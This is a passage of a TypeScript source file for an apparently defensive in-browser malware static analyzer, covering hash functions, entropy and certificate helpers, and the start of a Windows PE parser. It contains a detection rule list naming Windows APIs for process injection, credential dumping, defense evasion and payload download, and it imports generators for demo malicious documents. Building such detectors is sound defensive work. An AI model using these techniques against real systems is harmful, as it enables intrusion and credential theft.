/**
 * BloodDog Offline Universal File, Binary & Payload Static Analyzer Engine
 * 100% Pure In-Browser TypeScript — ZERO external requests, ZERO network calls,
 * works identically over file:// and https:// (including Pure-JS MD5/SHA-1/SHA-256).
 *
 * Supports:
 * - Windows PE / PE+ (.exe, .dll, .sys): headers, mitigations, sections+entropy,
 *   imports+suspicious API categorization, exports, PDB path, Authenticode X.509 cert, overlay
 * - Linux ELF (32/64 LE/BE): headers, PT_INTERP/NX/RELRO, sections+entropy,
 *   DT_NEEDED libs, dynamic symbols, Build-ID, stripped/Go/Rust/UPX detection
 * - macOS Mach-O (32/64 & Universal Fat): architectures, segments/sections+entropy,
 *   imported dylibs/frameworks, LC_CODE_SIGNATURE (CodeDirectory Ident/TeamID/Flags,
 *   Embedded Entitlements XML, CMS X.509 cert chain)
 * - Archives & Docs: ZIP/JAR/APK/Office (fflate entry audit + macro/double-ext detection), PDF tags
 * - Scripts & Long Text/Commands: language detection + multi-layer de-obfuscation pipeline
 *   (PowerShell backtick/concat/-f/[char]/-enc/Gzip/Deflate, Bash $'\x..'/base64/IFS,
 *   Python base64/zlib/chr, JS/VBS/PHP fromCharCode/atob/hex/URL) + single-byte XOR bruteforce
 */
import { gunzipSync, inflateSync, unzipSync, unzlibSync, zipSync } from 'fflate';
import { extractIOCs, type ExtractedIOCs } from './irUtils';
import { runStaticSolverStep } from './deobfSolver';
import {
  computePeAuthenticodeImageBytes,
  verifyMachOCodeSignature,
  verifyPeAuthenticode,
  type SignatureVerificationResult,
} from './signatureVerifier';
import {
  computeFileByteStats,
  computePeChecksum,
  computePeImphash,
  computeSHA512,
  detectExtensionMismatch,
  detectMimeType,
  inferMitreTactic,
  parseMachOExtendedMetadata,
  parsePeResources,
  parsePeRichHeader,
  parsePeTlsCallbacks,
  type BinaryExtendedMetadata,
  type FileByteStats,
  type FileDescriptionField,
  type FileDescriptionProfile,
  type MitreCapability,
} from './binaryMetadata';
export {
  computeSHA512,
  type BinaryExtendedMetadata,
  type FileByteStats,
  type FileDescriptionField,
  type FileDescriptionProfile,
  type MitreCapability,
} from './binaryMetadata';
import {
  createDemoMaliciousDocm,
  createDemoMaliciousLnk,
  createDemoPhishingEml,
  detectImagePolyglot,
  parseEmlDeep,
  parseLegacyOle2Office,
  parseOle2Cfbf,
  parseOoxmlOffice,
  parseOutlookMsg,
  parsePdfDeep,
  parseRtfDeep,
  parseWindowsLnk,
  type CertAnalysis,
  type EmailAnalysis,
  type EmbeddedChildArtifact,
  type ImagePolyglotInfo,
  type LnkAnalysis,
  type OfficeAnalysis,
  type PdfAnalysis,
} from './deepFileParsers';
import type { HostSeverity } from '../types/triage';

export { createDemoMaliciousLnk, createDemoPhishingEml };
export function createDemoOfficeDocm() {
  return createDemoMaliciousDocm(zipSync);
}

/* ============================================================================
   1. Pure-JS Cryptographic Hashers (works on file:// where crypto.subtle may not exist)
   ============================================================================ */

function toHexBytes(bytes: Uint8Array): string {
  let out = '';
  for (let i = 0; i < bytes.length; i++) {
    out += bytes[i].toString(16).padStart(2, '0');
  }
  return out;
}

const MD5_S = [
  7, 12, 17, 22, 7, 12, 17, 22, 7, 12, 17, 22, 7, 12, 17, 22,
  5, 9, 14, 20, 5, 9, 14, 20, 5, 9, 14, 20, 5, 9, 14, 20,
  4, 11, 16, 23, 4, 11, 16, 23, 4, 11, 16, 23, 4, 11, 16, 23,
  6, 10, 15, 21, 6, 10, 15, 21, 6, 10, 15, 21, 6, 10, 15, 21,
];
const MD5_K = (() => {
  const K = new Uint32Array(64);
  for (let i = 0; i < 64; i++) K[i] = Math.floor(Math.abs(Math.sin(i + 1)) * 0x100000000) >>> 0;
  return K;
})();

/** Zero-copy streaming MD5 (register-friendly inline loop, allocates only <=128B tail padding) */
export function computeMD5(data: Uint8Array): string {
  const origLen = data.length;
  const fullEnd = origLen & ~63;
  const rem = origLen - fullEnd;
  const tailLen = rem < 56 ? 64 : 128;
  const tail = new Uint8Array(tailLen);
  if (rem > 0) tail.set(data.subarray(fullEnd));
  tail[rem] = 0x80;
  const tailDv = new DataView(tail.buffer);
  tailDv.setUint32(tailLen - 8, (origLen * 8) >>> 0, true);
  tailDv.setUint32(tailLen - 4, Math.floor((origLen * 8) / 0x100000000) >>> 0, true);

  let a0 = 0x67452301;
  let b0 = 0xefcdab89;
  let c0 = 0x98badcfe;
  let d0 = 0x10325476;
  const M = new Uint32Array(16);
  const dataDv = fullEnd > 0 ? new DataView(data.buffer, data.byteOffset, data.byteLength) : null;

  for (let pass = 0; pass < 2; pass++) {
    const dv = pass === 0 ? dataDv : tailDv;
    if (!dv) continue;
    const limit = pass === 0 ? fullEnd : tailLen;
    for (let offset = 0; offset < limit; offset += 64) {
      for (let j = 0; j < 16; j++) M[j] = dv.getUint32(offset + j * 4, true);
      let A = a0;
      let B = b0;
      let C = c0;
      let D = d0;
      for (let i = 0; i < 64; i++) {
        let F = 0;
        let g = 0;
        if (i < 16) {
          F = (B & C) | (~B & D);
          g = i;
        } else if (i < 32) {
          F = (D & B) | (~D & C);
          g = (5 * i + 1) % 16;
        } else if (i < 48) {
          F = B ^ C ^ D;
          g = (3 * i + 5) % 16;
        } else {
          F = C ^ (B | ~D);
          g = (7 * i) % 16;
        }
        F = (F + A + MD5_K[i] + M[g]) >>> 0;
        A = D;
        D = C;
        C = B;
        B = (B + ((F << MD5_S[i]) | (F >>> (32 - MD5_S[i])))) >>> 0;
      }
      a0 = (a0 + A) >>> 0;
      b0 = (b0 + B) >>> 0;
      c0 = (c0 + C) >>> 0;
      d0 = (d0 + D) >>> 0;
    }
  }

  const out = new Uint8Array(16);
  const odv = new DataView(out.buffer);
  odv.setUint32(0, a0, true);
  odv.setUint32(4, b0, true);
  odv.setUint32(8, c0, true);
  odv.setUint32(12, d0, true);
  return toHexBytes(out);
}

/** Zero-copy streaming SHA-1 (register-friendly inline loop, allocates only <=128B tail padding) */
export function computeSHA1(data: Uint8Array): string {
  const origLen = data.length;
  const fullEnd = origLen & ~63;
  const rem = origLen - fullEnd;
  const tailLen = rem < 56 ? 64 : 128;
  const tail = new Uint8Array(tailLen);
  if (rem > 0) tail.set(data.subarray(fullEnd));
  tail[rem] = 0x80;
  const tailDv = new DataView(tail.buffer);
  tailDv.setUint32(tailLen - 8, Math.floor((origLen * 8) / 0x100000000) >>> 0, false);
  tailDv.setUint32(tailLen - 4, (origLen * 8) >>> 0, false);

  let h0 = 0x67452301;
  let h1 = 0xefcdab89;
  let h2 = 0x98badcfe;
  let h3 = 0x10325476;
  let h4 = 0xc3d2e1f0;
  const W = new Uint32Array(80);
  const dataDv = fullEnd > 0 ? new DataView(data.buffer, data.byteOffset, data.byteLength) : null;

  for (let pass = 0; pass < 2; pass++) {
    const dv = pass === 0 ? dataDv : tailDv;
    if (!dv) continue;
    const limit = pass === 0 ? fullEnd : tailLen;
    for (let offset = 0; offset < limit; offset += 64) {
      for (let i = 0; i < 16; i++) W[i] = dv.getUint32(offset + i * 4, false);
      for (let i = 16; i < 80; i++) {
        const x = W[i - 3] ^ W[i - 8] ^ W[i - 14] ^ W[i - 16];
        W[i] = ((x << 1) | (x >>> 31)) >>> 0;
      }
      let a = h0;
      let b = h1;
      let c = h2;
      let d = h3;
      let e = h4;
      for (let i = 0; i < 80; i++) {
        let f = 0;
        let k = 0;
        if (i < 20) {
          f = (b & c) | (~b & d);
          k = 0x5a827999;
        } else if (i < 40) {
          f = b ^ c ^ d;
          k = 0x6ed9eba1;
        } else if (i < 60) {
          f = (b & c) | (b & d) | (c & d);
          k = 0x8f1bbcdc;
        } else {
          f = b ^ c ^ d;
          k = 0xca62c1d6;
        }
        const temp = ((((a << 5) | (a >>> 27)) >>> 0) + f + e + k + W[i]) >>> 0;
        e = d;
        d = c;
        c = ((b << 30) | (b >>> 2)) >>> 0;
        b = a;
        a = temp;
      }
      h0 = (h0 + a) >>> 0;
      h1 = (h1 + b) >>> 0;
      h2 = (h2 + c) >>> 0;
      h3 = (h3 + d) >>> 0;
      h4 = (h4 + e) >>> 0;
    }
  }

  const out = new Uint8Array(20);
  const odv = new DataView(out.buffer);
  odv.setUint32(0, h0, false);
  odv.setUint32(4, h1, false);
  odv.setUint32(8, h2, false);
  odv.setUint32(12, h3, false);
  odv.setUint32(16, h4, false);
  return toHexBytes(out);
}

const SHA256_K = new Uint32Array([
  0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
  0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
  0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
  0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
  0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
  0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
  0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
  0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
]);

/** Zero-copy streaming SHA-256 (register-friendly inline loop, allocates only <=128B tail padding) */
export function computeSHA256(data: Uint8Array): string {
  const origLen = data.length;
  const fullEnd = origLen & ~63;
  const rem = origLen - fullEnd;
  const tailLen = rem < 56 ? 64 : 128;
  const tail = new Uint8Array(tailLen);
  if (rem > 0) tail.set(data.subarray(fullEnd));
  tail[rem] = 0x80;
  const tailDv = new DataView(tail.buffer);
  tailDv.setUint32(tailLen - 8, Math.floor((origLen * 8) / 0x100000000) >>> 0, false);
  tailDv.setUint32(tailLen - 4, (origLen * 8) >>> 0, false);

  let h0 = 0x6a09e667;
  let h1 = 0xbb67ae85;
  let h2 = 0x3c6ef372;
  let h3 = 0xa54ff53a;
  let h4 = 0x510e527f;
  let h5 = 0x9b05688c;
  let h6 = 0x1f83d9ab;
  let h7 = 0x5be0cd19;
  const W = new Uint32Array(64);
  const dataDv = fullEnd > 0 ? new DataView(data.buffer, data.byteOffset, data.byteLength) : null;

  for (let pass = 0; pass < 2; pass++) {
    const dv = pass === 0 ? dataDv : tailDv;
    if (!dv) continue;
    const limit = pass === 0 ? fullEnd : tailLen;
    for (let offset = 0; offset < limit; offset += 64) {
      for (let i = 0; i < 16; i++) W[i] = dv.getUint32(offset + i * 4, false);
      for (let i = 16; i < 64; i++) {
        const s0 =
          (((W[i - 15] >>> 7) | (W[i - 15] << 25)) ^
            ((W[i - 15] >>> 18) | (W[i - 15] << 14)) ^
            (W[i - 15] >>> 3)) >>>
          0;
        const s1 =
          (((W[i - 2] >>> 17) | (W[i - 2] << 15)) ^
            ((W[i - 2] >>> 19) | (W[i - 2] << 13)) ^
            (W[i - 2] >>> 10)) >>>
          0;
        W[i] = (W[i - 16] + s0 + W[i - 7] + s1) >>> 0;
      }
      let a = h0;
      let b = h1;
      let c = h2;
      let d = h3;
      let e = h4;
      let f = h5;
      let g = h6;
      let h = h7;
      for (let i = 0; i < 64; i++) {
        const S1 = (((e >>> 6) | (e << 26)) ^ ((e >>> 11) | (e << 21)) ^ ((e >>> 25) | (e << 7))) >>> 0;
        const ch = ((e & f) ^ (~e & g)) >>> 0;
        const temp1 = (h + S1 + ch + SHA256_K[i] + W[i]) >>> 0;
        const S0 = (((a >>> 2) | (a << 30)) ^ ((a >>> 13) | (a << 19)) ^ ((a >>> 22) | (a << 10))) >>> 0;
        const maj = ((a & b) ^ (a & c) ^ (b & c)) >>> 0;
        const temp2 = (S0 + maj) >>> 0;

        h = g;
        g = f;
        f = e;
        e = (d + temp1) >>> 0;
        d = c;
        c = b;
        b = a;
        a = (temp1 + temp2) >>> 0;
      }
      h0 = (h0 + a) >>> 0;
      h1 = (h1 + b) >>> 0;
      h2 = (h2 + c) >>> 0;
      h3 = (h3 + d) >>> 0;
      h4 = (h4 + e) >>> 0;
      h5 = (h5 + f) >>> 0;
      h6 = (h6 + g) >>> 0;
      h7 = (h7 + h) >>> 0;
    }
  }

  const out = new Uint8Array(32);
  const odv = new DataView(out.buffer);
  odv.setUint32(0, h0, false);
  odv.setUint32(4, h1, false);
  odv.setUint32(8, h2, false);
  odv.setUint32(12, h3, false);
  odv.setUint32(16, h4, false);
  odv.setUint32(20, h5, false);
  odv.setUint32(24, h6, false);
  odv.setUint32(28, h7, false);
  return toHexBytes(out);
}

/* ============================================================================
   2. Types & Interfaces
   ============================================================================ */

export const MAX_BROWSER_FILE_BYTES = 80 * 1024 * 1024; // 80 MB hard browser-safe cap
export const LARGE_FILE_FAST_BYTES = 12 * 1024 * 1024; // 12 MB fast-sampling mode threshold
export const MAX_ZIP_INFLATE_BYTES = 35 * 1024 * 1024; // 35 MB ZIP inflation cap to avoid browser OOM

export interface AnalysisProgress {
  fileName: string;
  fileSize: number;
  stage: string;
  percent: number;
}

export type ArtifactFormat =
  | 'PE'
  | 'ELF'
  | 'Mach-O'
  | 'EML'
  | 'MSG'
  | 'Office'
  | 'RTF'
  | 'ZIP'
  | 'PDF'
  | 'OLE2'
  | 'LNK'
  | 'Image'
  | 'Cert'
  | 'Script'
  | 'Text'
  | 'Binary';

export interface ArtifactFinding {
  id: string;
  severity: HostSeverity;
  category: string;
  mitre?: string;
  title: string;
  detail: string;
}

export interface BinarySection {
  name: string;
  virtualAddr: string;
  virtualSize: number;
  rawOffset: number;
  rawSize: number;
  permissions: string;
  entropy: number;
  flags: string[];
}

export interface SuspiciousApiHit {
  category: string;
  api: string;
  library: string;
  severity: HostSeverity;
}

export interface SignatureInfo {
  signed: boolean;
  type: 'Authenticode (PKCS#7)' | 'macOS CodeSignature' | 'Unsigned';
  statusLabel: string;
  identifier?: string;
  teamId?: string;
  flags?: string[];
  subjects: string[];
  issuers: string[];
  dates: string[];
  entitlementsXml?: string;
  riskyEntitlements?: string[];
  rawSize?: number;
  verification?: SignatureVerificationResult;
}

export interface BinaryInfo {
  platform: 'Windows' | 'Linux' | 'macOS';
  formatLabel: string;
  architecture: string;
  subType: string;
  entryPoint?: string;
  compileTime?: string;
  compileTimeSuspicious?: string;
  mitigations: Array<{ name: string; enabled: boolean; riskNote?: string }>;
  sections: BinarySection[];
  libraries: Array<{ name: string; functions: string[] }>;
  suspiciousApis: SuspiciousApiHit[];
  exports: string[];
  pdbPath?: string;
  buildId?: string;
  compilerHints: string[];
  overlay?: { offset: number; size: number; entropy: number; hint: string };
  fatArchitectures?: string[];
  signature: SignatureInfo;
  extended?: BinaryExtendedMetadata;
}

export interface ArchiveEntry {
  name: string;
  size: number;
  suspicious?: string;
}

export interface DeobfuscationLayer {
  step: number;
  technique: string;
  description: string;
  output: string;
}

export interface ExtractedStringsBucket {
  urls: string[];
  ips: string[];
  paths: string[];
  registry: string[];
  commands: string[];
  interesting: Array<{ offset: string; encoding: 'ASCII' | 'UTF-16LE'; value: string }>;
  totalExtracted: number;
}

export interface XorCandidate {
  keyHex: string;
  keyDec: number;
  score: number;
  preview: string;
  matchedKeywords: string[];
}

export interface ArtifactAnalysisResult {
  id: string;
  sourceKind: 'file' | 'text';
  fileName: string;
  analyzedAt: string;
  fileLastModified?: string;
  size: number;
  magicHex: string;
  format: ArtifactFormat;
  formatDescription: string;
  mimeType: string;
  scriptLanguage?: string;
  extensionMismatch?: string;
  hashes: {
    md5: string;
    sha1: string;
    sha256: string;
    sha512: string;
  };
  byteStats: FileByteStats;
  fileDescription: FileDescriptionProfile;
  capabilities: MitreCapability[];
  entropy: number;
  entropyProfile: Array<{ offset: number; entropy: number }>;
  riskScore: number;
  verdict: 'malicious' | 'suspicious' | 'caution' | 'clean';
  verdictLabel: string;
  findings: ArtifactFinding[];
  binary?: BinaryInfo;
  email?: EmailAnalysis;
  office?: OfficeAnalysis;
  pdf?: PdfAnalysis;
  lnk?: LnkAnalysis;
  imagePolyglot?: ImagePolyglotInfo;
  certificate?: CertAnalysis;
  archiveEntries?: ArchiveEntry[];
  archiveChildren?: EmbeddedChildArtifact[];
  pdfIndicators?: string[];
  deobfuscation: {
    layers: DeobfuscationLayer[];
    finalText: string;
    originalText?: string;
  };
  strings: ExtractedStringsBucket;
  iocs: ExtractedIOCs;
  rawBytes: Uint8Array;
}

/* ============================================================================
   3. Entropy, Magic & ASN.1 X.509 Helpers
   ============================================================================ */

export function calcEntropy(data: Uint8Array, start = 0, length = data.length - start): number {
  const end = Math.min(data.length, start + Math.max(0, length));
  const len = end - start;
  if (len <= 0) return 0;
  const counts = new Uint32Array(256);
  for (let i = start; i < end; i++) counts[data[i]]++;
  let ent = 0;
  for (let i = 0; i < 256; i++) {
    if (counts[i] === 0) continue;
    const p = counts[i] / len;
    ent -= p * Math.log2(p);
  }
  return Number(ent.toFixed(2));
}

function calcEntropyProfile(data: Uint8Array, maxBins = 64): Array<{ offset: number; entropy: number }> {
  if (data.length === 0) return [];
  const bins = Math.min(maxBins, Math.max(1, Math.ceil(data.length / 64)));
  const chunkSize = Math.max(1, Math.floor(data.length / bins));
  const sampleCap = 32768; // Sample up to 32 KB per bin so 80 MB files compute in < 5ms
  const profile: Array<{ offset: number; entropy: number }> = [];
  for (let i = 0; i < bins; i++) {
    const off = i * chunkSize;
    const rawLen = i === bins - 1 ? data.length - off : chunkSize;
    profile.push({ offset: off, entropy: calcEntropy(data, off, Math.min(rawLen, sampleCap)) });
  }
  return profile;
}

function readAscii(bytes: Uint8Array, offset: number, maxLen: number): string {
  let out = '';
  const end = Math.min(bytes.length, offset + maxLen);
  for (let i = offset; i < end; i++) {
    const c = bytes[i];
    if (c === 0) break;
    if (c >= 32 && c <= 126) out += String.fromCharCode(c);
  }
  return out;
}

/**
 * Pure-JS ASN.1 DER scanner for PKCS#7 / CMS / X.509 blobs:
 * Extracts readable CN / O / OU / C / Email attributes and certificate timestamps
 * without any external crypto libraries.
 */
function parseDerCertMetadata(blob: Uint8Array): {
  subjects: string[];
  issuers: string[];
  dates: string[];
} {
  const oidMap: Array<{ key: string; bytes: number[] }> = [
    { key: 'CN', bytes: [0x06, 0x03, 0x55, 0x04, 0x03] },
    { key: 'O', bytes: [0x06, 0x03, 0x55, 0x04, 0x0a] },
    { key: 'OU', bytes: [0x06, 0x03, 0x55, 0x04, 0x0b] },
    { key: 'C', bytes: [0x06, 0x03, 0x55, 0x04, 0x06] },
  ];

  const foundRdns: string[] = [];
  const seenRdns = new Set<string>();

  for (let i = 0; i < blob.length - 8; i++) {
    for (const oid of oidMap) {
      let match = true;
      for (let k = 0; k < oid.bytes.length; k++) {
        if (blob[i + k] !== oid.bytes[k]) {
          match = false;
          break;
        }
      }
      if (!match) continue;
      const valTagPos = i + oid.bytes.length;
      if (valTagPos + 2 >= blob.length) continue;
      const tag = blob[valTagPos];
      // PrintableString (0x13), UTF8String (0x0c), IA5String (0x16), TeletexString (0x14), BMPString (0x1e)
      if (![0x0c, 0x13, 0x14, 0x16, 0x1e].includes(tag)) continue;
      let len = blob[valTagPos + 1];
      let valStart = valTagPos + 2;
      if (len & 0x80) {
        const numBytes = len & 0x7f;
        if (numBytes > 2 || valStart + numBytes >= blob.length) continue;
        len = 0;
        for (let b = 0; b < numBytes; b++) len = (len << 8) | blob[valStart + b];
        valStart += numBytes;
      }
      if (len <= 0 || len > 160 || valStart + len > blob.length) continue;
      let text = '';
      if (tag === 0x1e) {
        // UTF-16BE BMPString
        for (let j = 0; j + 1 < len; j += 2) {
          text += String.fromCharCode((blob[valStart + j] << 8) | blob[valStart + j + 1]);
        }
      } else {
        try {
          text = new TextDecoder('utf-8', { fatal: false }).decode(
            blob.subarray(valStart, valStart + len),
          );
        } catch {
          text = readAscii(blob, valStart, len);
        }
      }
      text = text.replace(/[\x00-\x1f]/g, '').trim();
      if (text.length >= 2) {
        const entry = `${oid.key}=${text}`;
        if (!seenRdns.has(entry)) {
          seenRdns.add(entry);
          foundRdns.push(entry);
        }
      }
    }
  }

  // Extract UTCTime (0x17) / GeneralizedTime (0x18)
  const dates: string[] = [];
  const seenDates = new Set<string>();
  for (let i = 0; i < blob.length - 14; i++) {
    const t = blob[i];
    if (t === 0x17 && blob[i + 1] === 13 && blob[i + 14] === 0x5a) {
      const s = readAscii(blob, i + 2, 13);
      if (/^\d{12}Z$/.test(s)) {
        const yy = Number(s.slice(0, 2));
        const year = yy >= 70 ? 1900 + yy : 2000 + yy;
        const fmt = `${year}-${s.slice(2, 4)}-${s.slice(4, 6)} ${s.slice(6, 8)}:${s.slice(8, 10)} UTC`;
        if (!seenDates.has(fmt)) {
          seenDates.add(fmt);
          dates.push(fmt);
        }
      }
    } else if (t === 0x18 && blob[i + 1] === 15 && blob[i + 16] === 0x5a) {
      const s = readAscii(blob, i + 2, 15);
      if (/^\d{14}Z$/.test(s)) {
        const fmt = `${s.slice(0, 4)}-${s.slice(4, 6)}-${s.slice(6, 8)} ${s.slice(8, 10)}:${s.slice(10, 12)} UTC`;
        if (!seenDates.has(fmt)) {
          seenDates.add(fmt);
          dates.push(fmt);
        }
      }
    }
  }

  // Group CN/O items cleanly
  const subjects = foundRdns.filter((r) => r.startsWith('CN=') || r.startsWith('O=')).slice(0, 12);
  const issuers = foundRdns.filter((r) => r.startsWith('OU=') || r.startsWith('C=')).slice(0, 8);
  return { subjects, issuers, dates: dates.slice(0, 8) };
}

/* ============================================================================
   4. Windows PE / PE+ Parser
   ============================================================================ */

const PE_SUSPICIOUS_API_RULES: Array<{
  category: string;
  severity: HostSeverity;
  patterns: RegExp;
}> = [
  {
    category: '进程注入与内存操控',
    severity: 'critical',
    patterns:
      /^(VirtualAllocEx|WriteProcessMemory|CreateRemoteThread|CreateRemoteThreadEx|NtUnmapViewOfSection|ZwUnmapViewOfSection|QueueUserAPC|SetThreadContext|NtMapViewOfSection|NtCreateThreadEx|RtlCreateUserThread|VirtualProtectEx)$/i,
  },
  {
    category: '凭证窃取与权限提升',
    severity: 'critical',
    patterns:
      /^(MiniDumpWriteDump|LsaEnumerateLogonSessions|LsaGetLogonSessionData|CredEnumerate[AW]?|SamConnect|SamOpenUser|AdjustTokenPrivileges|OpenProcessToken|ImpersonateLoggedOnUser|DuplicateTokenEx|LogonUser[AW]?)$/i,
  },
  {
    category: '防御规避与反调试',
    severity: 'high',
    patterns:
      /^(CheckRemoteDebuggerPresent|NtQueryInformationProcess|AmsiScanBuffer|EtwEventWrite|NtSetInformationThread|VirtualProtect)$/i,
  },
  {
    category: '持久化与服务控制',
    severity: 'high',
    patterns:
      /^(CreateService[AW]?|ChangeServiceConfig[AW]?|StartService[AW]?|SchTasks)$/i,
  },
  {
    category: '反调试与注册表操作 (常规提示)',
    severity: 'low',
    patterns:
      /^(IsDebuggerPresent|RegSetValueEx[AW]?|RegCreateKeyEx[AW]?)$/i,
  },
  {
    category: '网络外联与载荷下载',
    severity: 'medium',
    patterns:
      /^(URLDownloadToFile[AW]?|InternetOpen[AW]?|InternetOpenUrl[AW]?|InternetConnect[AW]?|HttpSendRequest[AW]?|WinHttpOpen|WinHttpConnect|WinHttpSendRequest|WSAStartup|WSASocket[AW]?|connect|recv|send)$/i,
  },
  {
    category: '键鼠监控与系统枚举',
    severity: 'medium',
    patterns:
      /^(SetWindowsHookEx[AW]?|GetAsyncKeyState|GetKeyState|GetClipboardData|BitBlt|CreateToolhelp32Snapshot|EnumProcesses|Process32First[AW]?)$/i,
  },
];

function parsePE(bytes: Uint8Array, findings: ArtifactFinding[], fileName = 'sample.exe'): BinaryInfo | undefined {
  if (bytes.length < 0x40 || bytes[0] !== 0x4d || bytes[1] !== 0x5a) return undefined;
  const dv = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
  const peOffset = dv.getUint32(0x3c, true);
  if (peOffset + 24 > bytes.length) return undefined;
  if (
    bytes[peOffset] !== 0x50 ||
    bytes[peOffset + 1] !== 0x45 ||
    bytes[peOffset + 2] !== 0 ||
    bytes[peOffset + 3] !== 0
  ) {
    return undefined;
  }

  const machine = dv.getUint16(peOffset + 4, true);
  const numSections = dv.getUint16(peOffset + 6, true);
  const timeDateStamp = dv.getUint32(peOffset + 8, true);
  const optHeaderSize = dv.getUint16(peOffset + 20, true);
  const characteristics = dv.getUint16(peOffset + 22, true);

  const archMap: Record<number, string> = {
    0x014c: 'x86 (i386)',
    0x8664: 'x64 (AMD64)',
    0xaa64: 'ARM64',
    0x01c0: 'ARM',
    0x01c4: 'ARMv7 Thumb-2',
  };
  const architecture = archMap[machine] || `0x${machine.toString(16)}`;
  const isDll = Boolean(characteristics & 0x2000);
  const isSys = Boolean(characteristics & 0x1000);

  let compileTime = '未知 / 0';
  let compileTimeSuspicious: string | undefined;
  if (timeDateStamp > 0) {
    const dt = new Date(timeDateStamp * 1000);
    compileTime = dt.toISOString().replace('T', ' ').slice(0, 19) + ' UTC';
    const year = dt.getUTCFullYear();
    if (year < 1995 || year > new Date().getUTCFullYear() + 1) {
      compileTimeSuspicious = `编译时间戳异常 (${year})，疑似被篡改 (Timestomping) 或非标准链接器生成`;
    }
  } else {
    compileTimeSuspicious = '编译时间戳为 0（常见于 Go/Reproducible Build 或主动清除时间戳）';
  }

  const optOffset = peOffset + 24;
  let magic = 0;
  let isPE64 = false;
  let epRva = 0;
  let entryPoint = '0x0';
  let subsystem = 'Unknown';
  let dllChars = 0;
  let dataDirOffset = 0;
  let numDataDirs = 0;
  let imageBaseBig = 0n;
  let imageBaseStr: string | undefined;
  let sectionAlignmentStr: string | undefined;
  let fileAlignmentStr: string | undefined;
  let linkerVersionStr: string | undefined;
  let osVersionStr: string | undefined;
  let subsystemVersionStr: string | undefined;
  let headerChecksumVal = 0;

  if (optHeaderSize >= 24 && optOffset + optHeaderSize <= bytes.length) {
    magic = dv.getUint16(optOffset, true);
    isPE64 = magic === 0x20b;
    const majorLinker = bytes[optOffset + 2];
    const minorLinker = bytes[optOffset + 3];
    if (majorLinker || minorLinker) linkerVersionStr = `${majorLinker}.${minorLinker}`;
    epRva = dv.getUint32(optOffset + 16, true);
    entryPoint = `0x${epRva.toString(16).padStart(8, '0')}`;
    if (optHeaderSize >= 56) {
      imageBaseBig = isPE64 ? dv.getBigUint64(optOffset + 24, true) : BigInt(dv.getUint32(optOffset + 28, true));
      imageBaseStr = `0x${imageBaseBig.toString(16)}`;
      const secAlign = dv.getUint32(optOffset + 32, true);
      const fileAlign = dv.getUint32(optOffset + 36, true);
      if (secAlign) sectionAlignmentStr = `0x${secAlign.toString(16)}`;
      if (fileAlign) fileAlignmentStr = `0x${fileAlign.toString(16)}`;
      const majOs = dv.getUint16(optOffset + 40, true);
      const minOs = dv.getUint16(optOffset + 42, true);
      if (majOs || minOs) osVersionStr = `${majOs}.${minOs}`;
      const majSub = dv.getUint16(optOffset + 48, true);
      const minSub = dv.getUint16(optOffset + 50, true);
      if (majSub || minSub) subsystemVersionStr = `${majSub}.${minSub}`;
    }
    if (optHeaderSize >= 72) {
      headerChecksumVal = dv.getUint32(optOffset + 64, true);
      const subVal = dv.getUint16(optOffset + 68, true);
      const subMap: Record<number, string> = {
        1: 'Native / 内核驱动',
        2: 'Windows GUI',
        3: 'Windows CUI (控制台)',
        10: 'EFI 应用',
      };
      subsystem = subMap[subVal] || `Subsystem #${subVal}`;
      dllChars = dv.getUint16(optOffset + 70, true);
    }
    const rvaCountOff = optOffset + (isPE64 ? 108 : 92);
    if (rvaCountOff + 4 <= optOffset + optHeaderSize) {
      numDataDirs = Math.min(16, dv.getUint32(rvaCountOff, true));
      dataDirOffset = rvaCountOff + 4;
    }
  }

  const getDataDir = (idx: number): { rva: number; size: number } => {
    if (idx >= numDataDirs || dataDirOffset + (idx + 1) * 8 > bytes.length) {
      return { rva: 0, size: 0 };
    }
    return {
      rva: dv.getUint32(dataDirOffset + idx * 8, true),
      size: dv.getUint32(dataDirOffset + idx * 8 + 4, true),
    };
  };

  const mitigations: BinaryInfo['mitigations'] = [
    { name: 'ASLR', enabled: Boolean(dllChars & 0x0040), riskNote: '未启用地址随机化' },
    { name: 'DEP / NX', enabled: Boolean(dllChars & 0x0100), riskNote: '未启用数据执行保护' },
    { name: 'High-Entropy VA', enabled: Boolean(dllChars & 0x0020) },
    { name: 'CFG', enabled: Boolean(dllChars & 0x4000) },
    { name: 'Force Integrity', enabled: Boolean(dllChars & 0x0080) },
    { name: 'No SEH', enabled: Boolean(dllChars & 0x0400) },
  ];

  // Parse Sections
  const secTableOffset = optOffset + optHeaderSize;
  const sections: BinarySection[] = [];
  const rawSecMeta: Array<{ va: number; vs: number; rawPtr: number; rawSize: number }> = [];
  const compilerHints = new Set<string>();
  let maxSectionEnd = secTableOffset + numSections * 40;

  for (let i = 0; i < Math.min(numSections, 64); i++) {
    const off = secTableOffset + i * 40;
    if (off + 40 > bytes.length) break;
    const name = readAscii(bytes, off, 8) || `(sec_${i})`;
    const vs = dv.getUint32(off + 8, true);
    const va = dv.getUint32(off + 12, true);
    const rawSize = dv.getUint32(off + 16, true);
    const rawPtr = dv.getUint32(off + 20, true);
    const secChars = dv.getUint32(off + 36, true);

    const r = Boolean(secChars & 0x40000000);
    const w = Boolean(secChars & 0x80000000);
    const x = Boolean(secChars & 0x20000000);
    const perms = `${r ? 'R' : '-'}${w ? 'W' : '-'}${x ? 'X' : '-'}`;
    const ent = rawSize > 0 && rawPtr < bytes.length ? calcEntropy(bytes, rawPtr, rawSize) : 0;
